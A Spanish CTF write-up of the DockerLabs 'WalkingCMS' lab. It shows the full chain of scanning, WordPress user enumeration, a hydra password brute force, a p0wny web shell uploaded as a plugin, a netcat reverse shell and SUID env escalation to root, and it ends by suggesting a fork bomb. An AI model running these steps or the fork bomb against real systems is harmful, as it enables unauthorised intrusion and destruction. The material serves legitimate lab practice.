---
title: WalkingCMS DockerLabs WriteUp
Published: true
---

Hoy estaremos resolviendo la maquina `WalkingCMS` una maquina `Linux` bastante sencilla

Empezaremos con el reconocimiento incial con ayuda de `nmap`

```bash
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2 -oG allPorts

PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 64
```
- **`-p-`**: Escanea el rango completo de puertos.                                                                                                                                    
- **`-sS`**: TCP SYN Scan.                                                                                                                                                            
- **`--min-rate 5000`**: Envía 5000 paquetes por segundo.
- **`--open`**: Filtro de estado.                                                                                                                                                     
- **`-vvv`**: Verbosidad alta.                                                                                                                                                        
- **`-n`**: Evita la resolución DNS.                                                                                                                                                  
- **`-Pn`**: Omite el descubrimiento de hosts.                                                                                                                                        
- **`172.17.0.2`**: Objetivo.                                                                                                                                                         
- **`-oG allPorts`**: Guarda el escaneo en un fichero grepeable.

Solo encontramos abierto el puerto 80 por lo que procederemos a verlo desde el navegador 

![captura1](/assets/WalkingCMS/cap1.png)

Solo vemos la pagina default de apache por lo que procedemos a realizar fuzzing 

```bash
wfuzz -c --hw=933 --hc=404 -t 200 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt http://172.17.0.2/FUZZ

********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://172.17.0.2/FUZZ
Total requests: 220546

=====================================================================
ID           Response   Lines    Word       Chars       Payload                                                                                                              
=====================================================================

000000573:   301        0 L      0 W        0 Ch        "wordpress" 
```

Ojo!!!, encontramos un wordpress por ahi, al visitarlo podemos ver que la version es 7.2 y no tiene vulnerabilidades
Podriamos intentar enumerar usuarios usando el parametro `/?author=1` y vemos como nos muestra un usuario llamado `mario`

![captura2](/assets/WalkingCMS/cap2.png)

Intentemos validar ese usuario haciendo uso de el error de wordpress al introducir credenciales incorrectas 

<p align="center">
  <img src="/assets/WalkingCMS/cap3.png" alt="Descripción de la imagen" width="550">
</p>

Al introducir el usuario `admin` podemos ver como nos dice ***El usuario `admin` no esta registrado en este sitio***
Pero al probar con el usuario `mario` podemos ver como el error cambia y asi podriamos validar un usuario en wordpress

<p align="center">
  <img src="/assets/WalkingCMS/cap4.png/assets/WalkingCMS/cap4.pngmagen" width="550">
</p>

Como tenemos un usuario valido podriamos intentar bruteforcear la contraseña con ayuda de `hydra`


```bash
hydra -l mario -P /usr/share/wordlists/rockyou.txt 172.17.0.2 http-post-form "/wordpress/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Acceder:no es correcta"

[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking http-post-form://172.17.0.2:80/wordpress/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Acceder:no es correcta
[80][http-post-form] host: 172.17.0.2   login: `mario`   password: `love`
```

- **`-l`**: Usuario unico
- **`-P`**: Lista de contraseñas
- **`172.17.0.2`**: Objetivo
- **`http-post-form`**: Modulo y metodo HTTP
- **`/wordpress/wp-login.php`**: Especificacion del formulario
- **`log=^USER^&pwd=^PASS^&wp-submit=Acceder`**: Cuerpo de la peticion POST
- **`no es correcta`**: Condicion del fallo

Logramos conseguir credenciales validas para WordPress

Una vez dentro hay varias formas de ganar acceso a la maquina, como cambiando el template pero yo usare el metodo de subir un pluggin malicioso

Haremos uso de la `p0wny-shell` la cual tendremos que modificar el inicio para que nos lo detecte como plugin WordPress con el siguiente contenido
[p0wny-shell](https://github.com/flozz/p0wny-shell/blob/master/shell.php)

```bash
/*
Plugin Name: Webshell
Plugin URI: https://SrF4te.github.io
Description: Amazing WebSh3ll
Version: 1.0.0
Text Domain: webshell
Author: SrF4te
Author URI:https://SrF4te.github.io
*/
```
Una vez añadido eso en la parte superior comprimiremos `shell.php` para obtener un `shell.zip`

```bash
zip shell.php shell.zip
```
Y posteriormente subiremos el plugin

***Plugins > Añadir Plugin > Subir Plugin > Browse > Instalar Ahora***

![captura5](/assets/WalkingCMS/cap5.png)

Hacemos click en ***Activar Plugin*** y ya quedaria listo para usar

Podemos visitar `http://172.17.0.2/wordpress/wp-content/plugins/shell.php` y nos llevara a la WebShell que acabamos de subir 

Desde ahi podemos lanzarnos una revshell con bash, pondremos en escucha nuestro `netcat` en nuestra maquina atacante

```bash
nc -lnvp 443
```

Y en nuestra WebShell lo siguiente

![captura6](/assets/WalkingCMS/cap6.png)

Al darle al enter de un puñetazo al teclado en nuestro oyente logramos obtener la revshell

```bash
nc -lnvp 443
listening on [any] 443 ...
connect to [192.168.1.118] from (UNKNOWN) [172.17.0.2] 44254
bash: cannot set terminal process group (202): Inappropriate ioctl for device
bash: no job control in this shell
www-data@2c7baf6a4926:~/html/wordpress$
```

Por lo que procedemos a hacer el tratamiento de la `tty` para poder trabajar mas agusto

```bash
script /dev/null -c bash
Ctrl + z
stty raw -echo; fg
reset xterm

export TERM=xterm
export SHELL=bash

stty rows 48 columns 182
```

Al empezar la enumeracion del sistema podemos y buscar por binarios con permisos `SUID` podemos ver lo siguiente

```bash
www-data@2c7baf6a4926:~/html/wordpress$ find / -perm -4000 2>/dev/null
/usr/bin/env
/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/su
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/gpasswd
```
`env` se ve bastante jugozo, si nos dirigimos a `[GTFOBins](https://gtfobins.org/gtfobins/env/)` y buscamos por `env` y le decimos que tiene permisos `SUID` vemos una forma de obnener una shell con permisos de root

![captura7](/assets/WalkingCMS/cap7.png)

Probemos el comando

```bash
www-data@2c7baf6a4926:~/html/wordpress$ env /bin/sh -p
# whoami
root
# id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
```

Y listo, una maquina mas pwn3d donde podemos dejar un regalito con `:(){ :|:& };:`


